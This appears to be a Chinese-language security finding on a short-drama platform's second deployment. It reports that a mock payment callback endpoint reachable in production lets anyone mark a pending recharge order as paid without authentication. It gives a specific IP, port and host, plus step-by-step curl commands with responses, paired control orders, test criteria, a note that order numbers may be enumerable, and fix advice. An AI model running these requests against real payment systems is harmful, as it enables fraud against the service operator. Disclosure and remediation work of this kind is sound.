# 银河短剧第二部署 /api/pay/mock/{orderNo} 零鉴权支付状态篡改

## 一、漏洞本质

C 端「支付结果页倒计时结束自动确认支付」所用的模拟回调端点 `POST /api/pay/mock/{orderNo}` 被留在了生产环境，且**没有挂任何鉴权中间件**。任何能访问该端口的人，只要知道一个 `order_no`，就能把一笔待支付充值单直接翻成「支付成功」。

前端 bundle（`index-B33Iy3v4.js`）原文可佐证语义：

```js
Zx = e => typeof e == `number`
  ? e === 0 ? `pending` : e === 1 ? `success` : e === 2 ? `failed` : ...
Xx = { pending: { text: `待支付` }, ... }
H.post(`/pay/mock/${e}`)   // 支付结果页倒计时结束自动调用
```

即 `status: 0 = 待支付`、`1 = 支付成功`；该端点正是前端的「确认支付」动作。

## 二、前置条件

1. 第二部署源站可达（明文 HTTP、非标端口，本环境为 `154.91.82.188:8090`）。
2. 请求需带 `Host: <对外域名>` 以对齐 vhost（实测 catch-all，但不带 Host 可能落到默认站点）。
3. 一个可创建充值单的 C 端 token（JWT）——仅用于**建单和回查**，调用 mock 本身不需要任何凭据。
4. `curl --noproxy '*'` 直连。平台 mitm 代理会改写响应/串台，是本类验证最常见的假阴性来源。

## 三、复现步骤（六步，含配对对照）

```bash
IP=154.91.82.188; PORT=8090; HOSTH='h5.ytyhtu.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -H "Host: $HOSTH" -H "User-Agent: $UA")
TOK='<C端JWT>'
```

### 步骤 0｜基线：读侧鉴权前置正常

```bash
curl "${C[@]}" "http://$IP:$PORT/api/user/profile"
# → HTTP/1.1 401 Unauthorized | 21B {"error":"未授權"}
```

这一步是必要的阴性对照：证明该部署**不是**全站无鉴权，`pay/mock` 属单点漏挂。

### 步骤 1｜用 token 建两笔最小金额待支付单

```bash
curl "${C[@]}" -X POST -H 'Content-Type: application/json' -H "Authorization: Bearer $TOK" \
  --data '{"amount":100,"pay_method":"wechat","method":"wechat"}' \
  "http://$IP:$PORT/api/recharges"
# → 200 | 116B
# {"bonus":0,"credit_amount":100,"id":65,"message":"充值申請已提交","order_no":"17945580721717991565620363006"}

# 第二笔同参数（作为对照单，本轮 id=66）
curl "${C[@]}" -X POST -H 'Content-Type: application/json' -H "Authorization: Bearer $TOK" \
  --data '{"amount":100,"pay_method":"wechat","method":"wechat"}' \
  "http://$IP:$PORT/api/recharges"
# → 200 | 118B {"id":66,...,"order_no":"17945580756071733935620617490"}
```

### 步骤 2｜建立状态基线

```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "http://$IP:$PORT/api/recharges"
# → 200 | 572B
#   id=65 status=0 reviewed_at=null
#   id=66 status=0 reviewed_at=null
```

### 步骤 3｜核心：去掉 Authorization 调用 mock

```bash
curl -sS --noproxy '*' -D - -X POST \
  "http://$IP:$PORT/api/pay/mock/17945580721717991565620363006" \
  -H "Host: $HOSTH" -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' --data '{}'
# → HTTP/1.1 200 OK
#   Content-Length: 70
#   X-Request-Id: f6df1fd73961cc8932a8bc5169ea0132
#   Access-Control-Allow-Origin: *
#   {"ok":true,"order_no":"17945580721717991565620363006","status":"paid"}
```

请求头里**没有 Authorization、没有 Cookie**。换 `Authorization: Bearer total.garbage.token` 再打一次，同样 `200 paid` —— 说明该路由根本不读鉴权头，而不是「垃圾令牌被放行」。

### 步骤 4｜回查，配对对照

```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "http://$IP:$PORT/api/recharges"
# → 200 | 599B
#   id=65 status=1 reviewed_at="2026-11-13T16:21:41.704+08:00" updated_at="2026-11-13T16:21:41.706+08:00"  ← 被 mock 命中
#   id=66 status=0 reviewed_at=null                                                                    ← 同批对照，未调用
```

对照单保持 0 是关键：它排除了「定时任务/其他因素在批量改状态」，把翻转归因锁定到这一发零鉴权 POST。

### 步骤 5｜参数层语义（确认参数直达持久层）

```bash
# 不存在的单号 → 进查表分支后报错，不是被鉴权/参数层拦截
curl "${C[@]}" -X POST -H 'Content-Type: application/json' --data '{}' \
  "http://$IP:$PORT/api/pay/mock/17945580721717991565620369999"
# → HTTP/1.1 500 Internal Server Error | 28B {"error":"record not found"}

# 无 id → 404 "404 page not found"
# GET 该路径 → 404（POST-only）
```

## 四、判据汇总

四条同时满足才算命中：

| # | 观测 | 含义 |
|---|---|---|
| a | mock 请求无 Authorization / 无 Cookie，仍 `200 {"ok":true,"status":"paid"}` | 端点零鉴权 |
| b | 被调单 `status` 由 0 变 1，`reviewed_at` 写入 | 状态真实落库 |
| c | 同批对照单保持 `status=0`、`reviewed_at=null` | 排除定时任务等第三方因素 |
| d | 垃圾 token 同样 `200 paid` | 该路由不读鉴权头（而非令牌被接受） |

幂等性：重复调用同一 `orderNo` 仍返回 `200 {"ok":true,...,"status":"paid"}`。

## 五、边界与未验证项（不夸大）

- **已证**：订单支付状态可被零鉴权改写。
- **未证（推断）**：余额/额度联动增加。本次所用主站 token 的 `user_id=5620` 不在该部署用户表内，`/api/user/profile` 与 `/api/user/wallet-summary` 在 8090 均 `404|27B 用戶不存在`，`/api/finance/records` 为空数组，取不到余额基线，故余额变化属按代码语义的推断。
- **未做**：未对任何他人订单调用 mock（红线）。`order_no` 为 29 位 = 13 位毫秒时间戳 + 16 位（含 user_id 片段），随机段规律未验证；若可预测则可枚举他人订单号，属待验线索。
- **暴露面归属**：主站同路径 `404|18B`，该端点仅第二部署存在。

## 六、证伪条件

若同一 `orderNo` 去掉 Authorization 后返回 401/404/500，或调用后 `status` 仍为 0，或对照单也同步变为 1（说明是定时任务在改），则本条不成立。实测为 200 paid + 仅被调单翻转 + 对照保持 0，反证成立。

## 七、修复建议

- 从生产路由中移除 `/api/pay/mock/*`，或以编译期/环境变量开关默认关闭，仅在测试环境注册。
- 支付状态变更必须由**支付渠道服务端签名回调**驱动，且校验签名、金额、商户单号与订单归属，不允许客户端可直呼的「确认支付」写口。
- 若确需保留 mock，至少要求管理员身份 + 独立密钥 + 内网来源限制，并记录审计日志。